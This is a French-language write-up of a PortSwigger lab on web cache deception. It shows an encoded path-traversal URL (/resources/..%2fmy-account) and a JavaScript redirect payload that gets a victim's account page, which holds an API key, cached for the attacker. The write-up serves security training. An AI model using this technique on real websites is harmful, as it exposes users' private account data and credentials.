---
icon: shield-halved
---

# Tromper le cache via la normalisation côté serveur d’origine

### Exploiting origin server normalization for web cache deception

{% embed url="https://portswigger.net/web-security/web-cache-deception/lab-wcd-exploiting-origin-server-normalization" %}

#### Objectif du lab

Récupérer la **clé API** de l’utilisateur **carlos** en abusant d’un comportement de **cache** déclenché par une normalisation d’URL effectuée par le **serveur d’origine**.

#### Accès

* Connexion possible avec : **wiener:peter**
* Une liste de délimiteurs est fournie par le lab (delimiter list), mais ici l’attaque repose surtout sur `../` et l’encodage.

### 1) Observation

* Dans le répertoire **`/resources`**, on constate qu’il y a une **mise en cache active**.
* L’idée est donc de faire passer une page sensible (**`/my-account`**) pour une ressource “cachable”, en utilisant une **traversée de chemin** qui sera **normalisée** par le serveur d’origine.

<figure><img src="../../.gitbook/assets/image (81).png" alt=""><figcaption></figcaption></figure>

Exemple testé :

```bash
/resources/../my-account
```

<figure><img src="../../.gitbook/assets/{7AF1FB34-00D7-44D5-A8E7-7189C7B78048}.png" alt=""><figcaption></figcaption></figure>

### 2) Exploitation

#### Idée

1. Forcer la victime à charger une URL qui commence par **`/resources/`** (pour déclencher le cache).
2. Revenir vers **`/my-account`** via `../` (ou sa variante encodée).
3. Stocker la réponse dans le cache sous une clé “cachable”, puis récupérer ensuite la page cachée.

{% code overflow="wrap" %}
```javascript
<script>
document.location = "https://0ad700ba030812cd804d126b00d800a7.web-security-academy.net/resources/../my-account/?jordan";
</script>
```
{% endcode %}

D’après tes tests : **ça ne marche pas** dans cet état

<figure><img src="../../.gitbook/assets/{F01E230B-E798-4C4B-9FBB-B040ADAF802D}.png" alt=""><figcaption></figcaption></figure>

### 3) Contournement : encoder le retour arrière

Tu indiques qu’il faut **URL-encoder** le séparateur pour que la normalisation côté origine fonctionne correctement.

URL utilisée :

```bash
/resources/..%2fmy-account?jordan
```

Payload final :

```javascript
<script>
document.location = "https://0ad700ba030812cd804d126b00d800a7.web-security-academy.net/resources/..%2fmy-account?jordan";
</script>
```

Résultat : le serveur **interprète** l’URL comme prévu (normalisation), ce qui permet de poursuivre l’attaque de cache

<figure><img src="../../.gitbook/assets/{27976277-F399-4799-B5A7-CD12ADDA2FB9}.png" alt=""><figcaption></figcaption></figure>
